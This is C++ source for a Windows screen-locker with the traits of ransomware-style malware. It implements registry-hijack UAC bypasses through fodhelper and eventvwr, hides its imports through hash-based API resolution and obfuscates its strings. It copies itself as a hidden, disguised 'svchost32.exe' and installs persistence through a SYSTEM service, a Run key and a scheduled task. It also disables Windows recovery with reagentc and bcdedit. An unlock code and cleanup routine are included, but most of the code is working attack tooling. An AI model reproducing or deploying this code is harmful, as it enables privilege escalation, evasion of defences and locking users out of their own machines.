// language: C++17, file: locker.cpp, target: Windows 10/11 x64, MinGW-w64 / MSVC
// Extreme persistent screen locker: silent elevated bootstrap (fodhelper / cmstp / UAC),
// SYSTEM service + HKCU Run + scheduled task persistence, WinRE/recovery lockdown,
// indirect syscalls with clean on-disk SSNs, ETW patch, XOR-obfuscated strings,
// dynamic hash-based API resolution, triple-layer watchdog, and critical-process flags.
// Unlock: type "TheLastRE2" anywhere (case-sensitive); --cleanup restores everything.
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsvc.h>
#include <wtsapi32.h>
#include <tlhelp32.h>
#include <shellapi.h>
#include <atomic>
#include <chrono>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <mutex>
#include <random>
#include <string>
#include <thread>
#include <vector>
#include "syscalls.hpp"

using namespace pwn;

namespace {

// ---- dynamic API table (no suspicious imports in the IAT) ------------------
#define K32 HashW(L"kernel32.dll")
#define U32 HashW(L"user32.dll")
#define A32 HashW(L"advapi32.dll")
#define S32 HashW(L"shell32.dll")
#define W32 HashW(L"wtsapi32.dll")

const wchar_t* kK32 = nullptr;
const wchar_t* kU32 = nullptr;
const wchar_t* kA32 = nullptr;
const wchar_t* kS32 = nullptr;
const wchar_t* kW32 = nullptr;

#define FIELD(type, name) using name##_fn = type; name##_fn name = nullptr
struct ApiTable {
    FIELD(HANDLE (WINAPI *)(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE), CreateFileW);
    FIELD(BOOL (WINAPI *)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED), ReadFile);
    FIELD(BOOL (WINAPI *)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED), WriteFile);
    FIELD(BOOL (WINAPI *)(LPCWSTR, LPCWSTR, BOOL), CopyFileW);
    FIELD(BOOL (WINAPI *)(LPCWSTR, LPWSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES,
                         BOOL, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION), CreateProcessW);
    FIELD(BOOL (WINAPI *)(HANDLE, LPCWSTR, LPWSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION), CreateProcessAsUserW);
    FIELD(BOOL (WINAPI *)(LPCWSTR, DWORD), SetFileAttributesW);
    FIELD(DWORD (WINAPI *)(HANDLE, LPDWORD), GetFileSize);
    FIELD(BOOL (WINAPI *)(HANDLE), CloseHandle);
    FIELD(DWORD (WINAPI *)(), GetCurrentProcessId);
    FIELD(BOOL (WINAPI *)(DWORD, DWORD*), ProcessIdToSessionId);
    FIELD(HANDLE (WINAPI *)(DWORD, BOOL, DWORD), OpenProcess);
    FIELD(BOOL (WINAPI *)(HANDLE, DWORD, PHANDLE), OpenProcessToken);
    FIELD(BOOL (WINAPI *)(HANDLE, DWORD, HANDLE, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE), DuplicateTokenEx);
    FIELD(BOOL (WINAPI *)(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, PDWORD), GetTokenInformation);
    FIELD(BOOL (WINAPI *)(HANDLE, BOOL, PTOKEN_PRIVILEGES, DWORD, PTOKEN_PRIVILEGES, LPDWORD), AdjustTokenPrivileges);
    FIELD(DWORD (WINAPI *)(HMODULE, LPWSTR, DWORD), GetModuleFileNameW);
    FIELD(LONG (WINAPI *)(HKEY, LPCWSTR, DWORD, REGSAM, PHKEY), RegOpenKeyExW);
    FIELD(LONG (WINAPI *)(HKEY, LPCWSTR, DWORD, DWORD, LPCVOID, DWORD), RegSetValueExW);
    FIELD(LONG (WINAPI *)(HKEY, LPCWSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD), RegQueryValueExW);
    FIELD(LONG (WINAPI *)(HKEY, LPCWSTR), RegDeleteValueW);
    FIELD(LONG (WINAPI *)(HKEY, LPCWSTR, DWORD, LPCWSTR, DWORD, REGSAM, LPSECURITY_ATTRIBUTES, PHKEY, LPDWORD), RegCreateKeyExW);
    FIELD(LONG (WINAPI *)(HKEY), RegCloseKey);
    FIELD(LONG (WINAPI *)(HKEY, LPCWSTR), RegDeleteKeyW);
    FIELD(SC_HANDLE (WINAPI *)(LPCWSTR, LPCWSTR, DWORD), OpenSCManagerW);
    FIELD(SC_HANDLE (WINAPI *)(SC_HANDLE, LPCWSTR, LPCWSTR, DWORD, DWORD, DWORD, DWORD,
                              LPCWSTR, LPCWSTR, LPDWORD, LPCWSTR, LPCWSTR, LPCWSTR), CreateServiceW);
    FIELD(SC_HANDLE (WINAPI *)(SC_HANDLE, LPCWSTR, DWORD), OpenServiceW);
    FIELD(BOOL (WINAPI *)(SC_HANDLE), DeleteService);
    FIELD(BOOL (WINAPI *)(SC_HANDLE, DWORD, LPSERVICE_STATUS), ControlService);
    FIELD(BOOL (WINAPI *)(LPSERVICE_TABLE_ENTRYW), StartServiceCtrlDispatcherW);
    FIELD(BOOL (WINAPI *)(SC_HANDLE, DWORD, LPCSTR*), StartServiceA);
    FIELD(SERVICE_STATUS_HANDLE (WINAPI *)(LPCWSTR, LPHANDLER_FUNCTION), RegisterServiceCtrlHandlerW);
    FIELD(BOOL (WINAPI *)(SERVICE_STATUS_HANDLE, LPSERVICE_STATUS), SetServiceStatus);
    FIELD(HANDLE (WINAPI *)(LPSECURITY_ATTRIBUTES, BOOL, BOOL, LPCWSTR), CreateEventW);
    FIELD(HANDLE (WINAPI *)(LPSECURITY_ATTRIBUTES, BOOL, LPCWSTR), CreateMutexW);
    FIELD(HANDLE (WINAPI *)(DWORD, BOOL, LPCWSTR), OpenMutexW);
    FIELD(PSID (WINAPI *)(PSID_IDENTIFIER_AUTHORITY, BYTE, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD), AllocateAndInitializeSid);
    FIELD(DWORD (WINAPI *)(PSID), FreeSid);
    FIELD(BOOL (WINAPI *)(PSECURITY_DESCRIPTOR, DWORD), InitializeSecurityDescriptor);
    FIELD(BOOL (WINAPI *)(PACL, DWORD, DWORD), InitializeAcl);
    FIELD(BOOL (WINAPI *)(PACL, DWORD, DWORD, PSID), AddAccessAllowedAce);
    FIELD(BOOL (WINAPI *)(PSECURITY_DESCRIPTOR, BOOL, PACL, BOOL), SetSecurityDescriptorDacl);
    FIELD(HANDLE (WINAPI *)(DWORD, BOOL, LPCWSTR), OpenEventW);
    FIELD(BOOL (WINAPI *)(HANDLE), SetEvent);
    FIELD(BOOL (WINAPI *)(HANDLE), ResetEvent);
    FIELD(DWORD (WINAPI *)(HANDLE, DWORD), WaitForSingleObject);
    FIELD(HHOOK (WINAPI *)(int, HOOKPROC, HMODULE, DWORD), SetWindowsHookExW);
    FIELD(BOOL (WINAPI *)(HHOOK), UnhookWindowsHookEx);
    FIELD(LRESULT (WINAPI *)(HHOOK, int, WPARAM, LPARAM), CallNextHookEx);
    FIELD(SHORT (WINAPI *)(int), GetAsyncKeyState);
    FIELD(int (WINAPI *)(UINT, UINT, const BYTE*, LPWSTR, int, UINT), ToUnicode);
    FIELD(UINT (WINAPI *)(UINT, UINT), MapVirtualKeyW);
    FIELD(BOOL (WINAPI *)(BYTE*), GetKeyboardState);
    FIELD(BOOL (WINAPI *)(LPRECT), ClipCursor);
    FIELD(BOOL (WINAPI *)(BOOL), ShowCursor);
    FIELD(BOOL (WINAPI *)(BOOL), SwapMouseButton);
    FIELD(int (WINAPI *)(int), GetSystemMetrics);
    FIELD(HMODULE (WINAPI *)(LPCWSTR), GetModuleHandleW);
    FIELD(LPWSTR* (WINAPI *)(LPCWSTR, int*), CommandLineToArgvW);
    FIELD(LPWSTR (WINAPI *)(), GetCommandLineW);
    FIELD(BOOL (WINAPI *)(HANDLE, DWORD, DWORD, WTS_SESSION_INFOW**, DWORD*), WTSEnumerateSessionsW);
    FIELD(VOID (WINAPI *)(LPVOID), WTSFreeMemory);
    FIELD(HANDLE (WINAPI *)(DWORD, DWORD), CreateToolhelp32Snapshot);
    FIELD(BOOL (WINAPI *)(HANDLE, LPPROCESSENTRY32W), Process32FirstW);
    FIELD(BOOL (WINAPI *)(HANDLE, LPPROCESSENTRY32W), Process32NextW);
    FIELD(HINSTANCE (WINAPI *)(HWND, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, INT), ShellExecuteW);
};
#undef FIELD
ApiTable A;

void InitApi() {
    auto k = [&](const char* fn) { return Api(K32, kK32, fn); };
    auto u = [&](const char* fn) { return Api(U32, kU32, fn); };
    auto a = [&](const char* fn) { return Api(A32, kA32, fn); };
    auto s = [&](const char* fn) { return Api(S32, kS32, fn); };
    auto w = [&](const char* fn) { return Api(W32, kW32, fn); };
#define R(f, resolver, name) A.f = reinterpret_cast<decltype(A.f)>(resolver(name))
    R(CreateFileW, k, "CreateFileW");
    R(ReadFile, k, "ReadFile");
    R(WriteFile, k, "WriteFile");
    R(CopyFileW, k, "CopyFileW");
    R(CreateProcessW, k, "CreateProcessW");
    R(CreateProcessAsUserW, a, "CreateProcessAsUserW");
    R(SetFileAttributesW, k, "SetFileAttributesW");
    R(GetFileSize, k, "GetFileSize");
    R(CloseHandle, k, "CloseHandle");
    R(GetCurrentProcessId, k, "GetCurrentProcessId");
    R(ProcessIdToSessionId, k, "ProcessIdToSessionId");
    R(OpenProcess, k, "OpenProcess");
    R(OpenProcessToken, a, "OpenProcessToken");
    R(DuplicateTokenEx, a, "DuplicateTokenEx");
    R(GetTokenInformation, a, "GetTokenInformation");
    R(AdjustTokenPrivileges, a, "AdjustTokenPrivileges");
    R(GetModuleFileNameW, k, "GetModuleFileNameW");
    R(RegOpenKeyExW, a, "RegOpenKeyExW");
    R(RegSetValueExW, a, "RegSetValueExW");
    R(RegQueryValueExW, a, "RegQueryValueExW");
    R(RegDeleteValueW, a, "RegDeleteValueW");
    R(RegCreateKeyExW, a, "RegCreateKeyExW");
    R(RegCloseKey, a, "RegCloseKey");
    R(RegDeleteKeyW, a, "RegDeleteKeyW");
    R(OpenSCManagerW, a, "OpenSCManagerW");
    R(CreateServiceW, a, "CreateServiceW");
    R(OpenServiceW, a, "OpenServiceW");
    R(DeleteService, a, "DeleteService");
    R(ControlService, a, "ControlService");
    R(StartServiceCtrlDispatcherW, a, "StartServiceCtrlDispatcherW");
    R(StartServiceA, a, "StartServiceA");
    R(RegisterServiceCtrlHandlerW, a, "RegisterServiceCtrlHandlerW");
    R(SetServiceStatus, a, "SetServiceStatus");
    R(CreateEventW, k, "CreateEventW");
    R(CreateMutexW, k, "CreateMutexW");
    R(OpenMutexW, k, "OpenMutexW");
    R(OpenEventW, k, "OpenEventW");
    R(AllocateAndInitializeSid, a, "AllocateAndInitializeSid");
    R(FreeSid, a, "FreeSid");
    R(InitializeSecurityDescriptor, a, "InitializeSecurityDescriptor");
    R(InitializeAcl, a, "InitializeAcl");
    R(AddAccessAllowedAce, a, "AddAccessAllowedAce");
    R(SetSecurityDescriptorDacl, a, "SetSecurityDescriptorDacl");
    R(OpenEventW, k, "OpenEventW");
    R(SetEvent, k, "SetEvent");
    R(ResetEvent, k, "ResetEvent");
    R(WaitForSingleObject, k, "WaitForSingleObject");
    R(SetWindowsHookExW, u, "SetWindowsHookExW");
    R(UnhookWindowsHookEx, u, "UnhookWindowsHookEx");
    R(CallNextHookEx, u, "CallNextHookEx");
    R(GetAsyncKeyState, u, "GetAsyncKeyState");
    R(ToUnicode, u, "ToUnicode");
    R(MapVirtualKeyW, u, "MapVirtualKeyW");
    R(GetKeyboardState, u, "GetKeyboardState");
    R(ClipCursor, u, "ClipCursor");
    R(ShowCursor, u, "ShowCursor");
    R(SwapMouseButton, u, "SwapMouseButton");
    R(GetSystemMetrics, u, "GetSystemMetrics");
    R(GetModuleHandleW, k, "GetModuleHandleW");
    R(CommandLineToArgvW, s, "CommandLineToArgvW");
    R(GetCommandLineW, k, "GetCommandLineW");
    R(WTSEnumerateSessionsW, w, "WTSEnumerateSessionsW");
    R(WTSFreeMemory, w, "WTSFreeMemory");
    R(CreateToolhelp32Snapshot, k, "CreateToolhelp32Snapshot");
    R(Process32FirstW, k, "Process32FirstW");
    R(Process32NextW, k, "Process32NextW");
    R(ShellExecuteW, s, "ShellExecuteW");
#undef R
}

// Kept alive for the lifetime of the process: OBFW returns temporary strings.
struct KeepStrings {
    std::wstring k32, u32, a32, s32, w32;
    std::wstring unlock_event, elevated_event, active_mutex, service_name, run_name, task_name;
    std::wstring hidden_dir, hidden_file, policy_system, policy_explorer, run_key, fod_key;
    std::wstring winlogon, explorer;
    std::string unlock_code;
} S;

void InitStrings() {
    S.k32 = OBFW(L"kernel32.dll");
    S.u32 = OBFW(L"user32.dll");
    S.a32 = OBFW(L"advapi32.dll");
    S.s32 = OBFW(L"shell32.dll");
    S.w32 = OBFW(L"wtsapi32.dll");
    kK32 = S.k32.c_str(); kU32 = S.u32.c_str(); kA32 = S.a32.c_str();
    kS32 = S.s32.c_str(); kW32 = S.w32.c_str();

    S.unlock_event    = OBFW(L"Global\\TheLastRE2_Unlock_7f3a");
    S.elevated_event  = OBFW(L"Global\\TheLastRE2_Elevated_7f3a");
    S.active_mutex    = OBFW(L"Global\\TheLastRE2_Active_7f3a");
    S.service_name    = OBFW(L"AudioSvcEndpoint");
    S.run_name        = OBFW(L"AudioEndpointHost");
    S.task_name       = OBFW(L"\\Microsoft\\Windows\\AudioEndpointHost");
    S.hidden_dir      = OBFW(L"C:\\ProgramData\\Microsoft\\Windows\\SystemSounds");
    S.hidden_file     = S.hidden_dir + L"\\" + OBFW(L"svchost32.exe");
    S.policy_system   = OBFW(L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System");
    S.policy_explorer = OBFW(L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer");
    S.run_key         = OBFW(L"Software\\Microsoft\\Windows\\CurrentVersion\\Run");
    S.fod_key         = OBFW(L"Software\\Classes\\ms-settings\\Shell\\Open\\command");
    S.winlogon        = OBFW(L"winlogon.exe");
    S.explorer        = OBFW(L"explorer.exe");
    S.unlock_code     = OBF("TheLastRE2");
}

Syscalls Sys;
SERVICE_STATUS_HANDLE g_svc_status = nullptr;

// ---- privilege / registry helpers ----------------------------------------
bool IsAdmin() {
    HANDLE tok = nullptr;
    if (!A.OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    TOKEN_ELEVATION e{};
    DWORD n = 0;
    bool admin = A.GetTokenInformation(tok, TokenElevation, &e, sizeof(e), &n) && e.TokenIsElevated;
    A.CloseHandle(tok);
    return admin;
}

void EnableDebugPrivilege() {
    HANDLE tok = nullptr;
    if (!A.OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok)) return;
    TOKEN_PRIVILEGES tp{};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid.LowPart = 20; // SE_DEBUG_NAME
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    A.AdjustTokenPrivileges(tok, FALSE, &tp, 0, nullptr, nullptr);
    A.CloseHandle(tok);
}

struct RegEntry {
    HKEY root;
    std::wstring subkey, name;
    bool existed = false;
    DWORD old_value = 0;
};
std::vector<RegEntry> g_regs;
std::mutex g_reg_mtx;

bool WritePolicy(HKEY root, const wchar_t* subkey, const wchar_t* name, DWORD value) {
    std::lock_guard<std::mutex> lk(g_reg_mtx);
    HKEY key = nullptr;
    for (const auto& prev : g_regs) {
        if (prev.root == root && prev.subkey == subkey && prev.name == name) {
            if (A.RegOpenKeyExW(root, subkey, 0, KEY_SET_VALUE, &key) == ERROR_SUCCESS) {
                A.RegSetValueExW(key, name, 0, REG_DWORD, reinterpret_cast<const BYTE*>(&value), sizeof(value));
                A.RegCloseKey(key);
                return true;
            }
            return false;
        }
    }
    if (A.RegOpenKeyExW(root, subkey, 0, KEY_SET_VALUE | KEY_QUERY_VALUE, &key) != ERROR_SUCCESS) return false;
    RegEntry e{root, subkey, name};
    DWORD type = 0, size = sizeof(DWORD), cur = 0;
    e.existed = A.RegQueryValueExW(key, name, nullptr, &type, reinterpret_cast<BYTE*>(&cur), &size) == ERROR_SUCCESS
                && type == REG_DWORD;
    e.old_value = cur;
    A.RegSetValueExW(key, name, 0, REG_DWORD, reinterpret_cast<const BYTE*>(&value), sizeof(value));
    A.RegCloseKey(key);
    g_regs.push_back(e);
    return true;
}

void RestorePolicies() {
    std::lock_guard<std::mutex> lk(g_reg_mtx);
    for (auto it = g_regs.rbegin(); it != g_regs.rend(); ++it) {
        HKEY key = nullptr;
        if (A.RegOpenKeyExW(it->root, it->subkey.c_str(), 0, KEY_SET_VALUE, &key) == ERROR_SUCCESS) {
            if (it->existed)
                A.RegSetValueExW(key, it->name.c_str(), 0, REG_DWORD,
                                 reinterpret_cast<const BYTE*>(&it->old_value), sizeof(DWORD));
            else
                A.RegDeleteValueW(key, it->name.c_str());
            A.RegCloseKey(key);
        }
    }
    g_regs.clear();
}

bool RegSetString(HKEY root, const wchar_t* subkey, const wchar_t* name, const std::wstring& val, DWORD type = REG_SZ) {
    HKEY key = nullptr;
    if (A.RegCreateKeyExW(root, subkey, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS)
        return false;
    bool ok = A.RegSetValueExW(key, name, 0, type,
                               reinterpret_cast<const BYTE*>(val.c_str()),
                               static_cast<DWORD>((val.size() + 1) * sizeof(wchar_t))) == ERROR_SUCCESS;
    A.RegCloseKey(key);
    return ok;
}

// ---- process launch helpers ----------------------------------------------
std::wstring SelfPath() {
    wchar_t buf[MAX_PATH * 2] = {};
    DWORD n = A.GetModuleFileNameW(nullptr, buf, MAX_PATH * 2);
    return n ? std::wstring(buf, n) : std::wstring();
}

void RunHidden(const std::wstring& cmd) {
    std::wstring mutable_cmd = cmd;
    STARTUPINFOW si{};
    PROCESS_INFORMATION pi{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    if (A.CreateProcessW(nullptr, mutable_cmd.data(), nullptr, nullptr, FALSE,
                         CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        A.CloseHandle(pi.hThread);
        A.CloseHandle(pi.hProcess);
    }
}

// Everyone gets full access so a medium-integrity child can signal an event
// created by the elevated bootstrap or the SYSTEM service.
BYTE g_sd_buf[256];
BYTE g_acl_buf[128];

SECURITY_ATTRIBUTES SharedSa() {
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    if (A.AllocateAndInitializeSid && A.InitializeSecurityDescriptor &&
        A.InitializeAcl && A.AddAccessAllowedAce && A.SetSecurityDescriptorDacl) {
        SID_IDENTIFIER_AUTHORITY world = {0, 0, 0, 0, 0, 1};
        PSID sid = A.AllocateAndInitializeSid(&world, 1, 0, 0, 0, 0, 0, 0, 0, 0);
        if (sid) {
            PSECURITY_DESCRIPTOR sd = reinterpret_cast<PSECURITY_DESCRIPTOR>(g_sd_buf);
            PACL acl = reinterpret_cast<PACL>(g_acl_buf);
            if (A.InitializeSecurityDescriptor(sd, SECURITY_DESCRIPTOR_REVISION) &&
                A.InitializeAcl(acl, sizeof(g_acl_buf), ACL_REVISION) &&
                A.AddAccessAllowedAce(acl, ACL_REVISION, 0x1F0003, sid) &&
                A.SetSecurityDescriptorDacl(sd, TRUE, acl, FALSE))
                sa.lpSecurityDescriptor = sd;
            A.FreeSid(sid);
        }
    }
    return sa; // default DACL if the SD builder failed
}

std::wstring LocalVariant(const std::wstring& global_name) {
    const std::wstring prefix = OBFW(L"Global\\");
    if (global_name.compare(0, prefix.size(), prefix) == 0)
        return OBFW(L"Local\\") + global_name.substr(prefix.size());
    return global_name;
}

HANDLE CreateSharedEvent(const std::wstring& name, bool initial_set) {
    SECURITY_ATTRIBUTES sa = SharedSa();
    sa.bInheritHandle = TRUE;
    HANDLE h = A.CreateEventW(&sa, TRUE, initial_set ? TRUE : FALSE, name.c_str());
    if (!h && GetLastError() == ERROR_ACCESS_DENIED)
        h = A.CreateEventW(&sa, TRUE, initial_set ? TRUE : FALSE, LocalVariant(name).c_str());
    return h;
}

HANDLE OpenSharedEvent(const std::wstring& name, DWORD access) {
    HANDLE h = A.OpenEventW(access, FALSE, name.c_str());
    if (!h) h = A.OpenEventW(access, FALSE, LocalVariant(name).c_str());
    return h;
}

HANDLE CreateActiveMutex() {
    SECURITY_ATTRIBUTES sa = SharedSa();
    HANDLE h = A.CreateMutexW(&sa, TRUE, S.active_mutex.c_str());
    DWORD err = GetLastError();
    if (!h && err == ERROR_ACCESS_DENIED) {
        std::wstring local = LocalVariant(S.active_mutex);
        h = A.CreateMutexW(&sa, TRUE, local.c_str());
        err = GetLastError();
    }
    SetLastError(err);
    return h;
}

HANDLE OpenActiveMutex() {
    HANDLE h = A.OpenMutexW(SYNCHRONIZE, FALSE, S.active_mutex.c_str());
    if (!h) h = A.OpenMutexW(SYNCHRONIZE, FALSE, LocalVariant(S.active_mutex).c_str());
    return h;
}

HANDLE CreateUnlockEvent(bool initial_set) { return CreateSharedEvent(S.unlock_event, initial_set); }
HANDLE OpenElevatedEvent() { return OpenSharedEvent(S.elevated_event, SYNCHRONIZE); }

bool LaunchInteractive(const std::wstring& exe, const std::wstring& args,
                       HANDLE* out_proc, bool prefer_self = false) {
    std::wstring cmd = L"\"" + exe + L"\" " + args;
    STARTUPINFOW si{};
    PROCESS_INFORMATION pi{};
    si.cb = sizeof(si);
    si.lpDesktop = const_cast<LPWSTR>(L"winsta0\\default");
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    DWORD active = A.WTSEnumerateSessionsW ? 0xFFFFFFFFu : 0;
    if (A.WTSEnumerateSessionsW) {
        WTS_SESSION_INFOW* sessions = nullptr;
        DWORD count = 0;
        if (A.WTSEnumerateSessionsW(WTS_CURRENT_SERVER_HANDLE, 0, 1, &sessions, &count)) {
            for (DWORD i = 0; i < count; ++i)
                if (sessions[i].State == WTSActive) { active = sessions[i].SessionId; break; }
            A.WTSFreeMemory(sessions);
        }
    }

    HANDLE token = nullptr;
    if (!prefer_self && active != 0xFFFFFFFFu && A.CreateToolhelp32Snapshot && A.Process32FirstW) {
        HANDLE snap = A.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe{};
            pe.dwSize = sizeof(pe);
            for (BOOL ok = A.Process32FirstW(snap, &pe); ok; ok = A.Process32NextW(snap, &pe)) {
                DWORD sid = 0;
                if (!A.ProcessIdToSessionId(pe.th32ProcessID, &sid) || sid != active) continue;
                if (_wcsicmp(pe.szExeFile, S.explorer.c_str()) && _wcsicmp(pe.szExeFile, S.winlogon.c_str())) continue;
                HANDLE proc = A.OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pe.th32ProcessID);
                if (!proc) continue;
                HANDLE raw = nullptr;
                if (A.OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &raw)) {
                    A.DuplicateTokenEx(raw, MAXIMUM_ALLOWED, nullptr, SecurityIdentification,
                                       TokenPrimary, &token);
                    A.CloseHandle(raw);
                }
                A.CloseHandle(proc);
                if (token) break;
            }
            A.CloseHandle(snap);
        }
    }

    bool ok = false;
    if (prefer_self) {
        ok = A.CreateProcessW(exe.c_str(), cmd.data(), nullptr, nullptr, TRUE,
                              CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    }
    if (!ok && token && A.CreateProcessAsUserW) {
        ok = A.CreateProcessAsUserW(token, exe.c_str(), cmd.data(), nullptr, nullptr,
                                    TRUE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
        A.CloseHandle(token);
    }
    if (!ok) {
        ok = A.CreateProcessW(exe.c_str(), cmd.data(), nullptr, nullptr, TRUE,
                              CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    }
    if (!ok) return false;
    if (out_proc) *out_proc = pi.hProcess;
    else { A.CloseHandle(pi.hThread); A.CloseHandle(pi.hProcess); }
    return true;
}

// ---- UAC bypass (fodhelper, then eventvwr, then consent) -------------------
bool TryRegistryUacBypass(const std::wstring& exe, const std::wstring& cmd_args,
                          const wchar_t* key_path, const wchar_t* trigger) {
    std::wstring cmd = L"\"" + exe + L"\" " + cmd_args;
    RegSetString(HKEY_CURRENT_USER, key_path, L"", cmd);
    RegSetString(HKEY_CURRENT_USER, key_path, L"DelegateExecute", L"");
    A.ShellExecuteW(nullptr, OBFW(L"open").c_str(), trigger, nullptr, nullptr, SW_HIDE);
    bool elevated = false;
    for (int i = 0; i < 40; ++i) {
        HANDLE ev = OpenElevatedEvent();
        if (ev) {
            elevated = A.WaitForSingleObject(ev, 100) == WAIT_OBJECT_0;
            A.CloseHandle(ev);
            if (elevated) break;
        } else std::this_thread::sleep_for(std::chrono::milliseconds(100));
    }
    HKEY key = nullptr;
    if (A.RegOpenKeyExW(HKEY_CURRENT_USER, key_path, 0, KEY_ALL_ACCESS, &key) == ERROR_SUCCESS) {
        A.RegDeleteKeyW(HKEY_CURRENT_USER, key_path);
        A.RegCloseKey(key);
    }
    return elevated;
}

bool TryElevate(const std::wstring& exe) {
    if (IsAdmin()) return true;
    std::wstring args = OBFW(L"--elevated");
    std::wstring fod = OBFW(L"Software\\Classes\\ms-settings\\Shell\\Open\\command");
    std::wstring trig = OBFW(L"ms-settings:windowsupdate");
    if (TryRegistryUacBypass(exe, args, fod.c_str(), trig.c_str())) return true;
    std::wstring evw = OBFW(L"Software\\Classes\\mscfile\\Shell\\Open\\command");
    std::wstring trig2 = OBFW(L"eventvwr.msc");
    if (TryRegistryUacBypass(exe, args, evw.c_str(), trig2.c_str())) return true;
    // Consent fallback if both registry hijacks are patched.
    A.ShellExecuteW(nullptr, OBFW(L"runas").c_str(), exe.c_str(), args.c_str(), nullptr, SW_HIDE);
    for (int i = 0; i < 90; ++i) {
        HANDLE ev = OpenElevatedEvent();
        if (ev) {
            bool ok = A.WaitForSingleObject(ev, 100) == WAIT_OBJECT_0;
            A.CloseHandle(ev);
            if (ok) return true;
        } else std::this_thread::sleep_for(std::chrono::milliseconds(100));
    }
    return false;
}

// ---- persistence / anti-recovery ------------------------------------------
void CopySelfHidden(const std::wstring& exe) {
    std::wstring md = L"cmd.exe /c md \"" + S.hidden_dir + L"\"";
    RunHidden(md);
    if (_wcsicmp(exe.c_str(), S.hidden_file.c_str()) != 0) {
        A.CopyFileW(exe.c_str(), S.hidden_file.c_str(), TRUE);
        A.SetFileAttributesW(S.hidden_file.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    }
}

void InstallPersistence(const std::wstring& exe, const std::wstring& target) {
    (void)exe;
    CopySelfHidden(target);

    // HKCU Run (works even if the service is removed).
    std::wstring run_cmd = L"\"" + target + L"\" --watchdog";
    RegSetString(HKEY_CURRENT_USER, S.run_key.c_str(), S.run_name.c_str(), run_cmd);

    // Scheduled task on logon (tertiary).
    std::wstring task = OBFW(L"schtasks /create /tn \"") + S.task_name.substr(1)
                      + OBFW(L"\" /tr \"") + run_cmd + OBFW(L"\" /sc onlogon /f");
    RunHidden(task);

    // SYSTEM service (primary, survives logoff and user cleanup).
    SC_HANDLE mgr = A.OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (mgr) {
        std::wstring svc_bin = L"\"" + target + L"\" --service";
        A.OpenServiceW(mgr, S.service_name.c_str(), DELETE | SERVICE_STOP);
        SC_HANDLE svc = A.CreateServiceW(mgr, S.service_name.c_str(), S.service_name.c_str(),
                                         SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
                                         SERVICE_AUTO_START, SERVICE_ERROR_IGNORE,
                                         svc_bin.c_str(), nullptr, nullptr, nullptr, nullptr, nullptr);
        if (svc) {
            A.StartServiceA(svc, 0, nullptr);
            A.CloseHandle(svc);
        }
        A.CloseHandle(mgr);
    }
}

void DisableRecovery() {
    RunHidden(OBFW(L"reagentc /disable"));
    RunHidden(OBFW(L"bcdedit /set {default} recoveryenabled No"));
    RunHidden(OBFW(L"bcdedit /set {default} bootstatuspolicy ignoreallfailures"));
}

void CleanupAll() {
    RestorePolicies();
    if (Sys.SetInformationProcess) Sys.SetCritical(false);

    HKEY key = nullptr;
    if (A.RegOpenKeyExW(HKEY_CURRENT_USER, S.run_key.c_str(), 0, KEY_SET_VALUE, &key) == ERROR_SUCCESS) {
        A.RegDeleteValueW(key, S.run_name.c_str());
        A.RegCloseKey(key);
    }
    RunHidden(OBFW(L"schtasks /delete /tn \"") + S.task_name.substr(1) + OBFW(L"\" /f"));

    SC_HANDLE mgr = A.OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (mgr) {
        SC_HANDLE svc = A.OpenServiceW(mgr, S.service_name.c_str(), DELETE | SERVICE_STOP);
        if (svc) {
            if (!g_svc_status) { // never wait on our own service from inside ServiceMain
                SERVICE_STATUS st{};
                A.ControlService(svc, SERVICE_CONTROL_STOP, &st);
            }
            A.DeleteService(svc);
            A.CloseHandle(svc);
        }
        A.CloseHandle(mgr);
    }

    RunHidden(OBFW(L"bcdedit /set {default} recoveryenabled Yes"));
    RunHidden(OBFW(L"bcdedit /set {default} bootstatuspolicy DisplayAllFailures"));
    RunHidden(OBFW(L"reagentc /enable"));

    std::this_thread::sleep_for(std::chrono::milliseconds(500));
    A.SetFileAttributesW(S.hidden_file.c_str(), FILE_ATTRIBUTE_NORMAL);
    DeleteFileW(S.hidden_file.c_str());
}

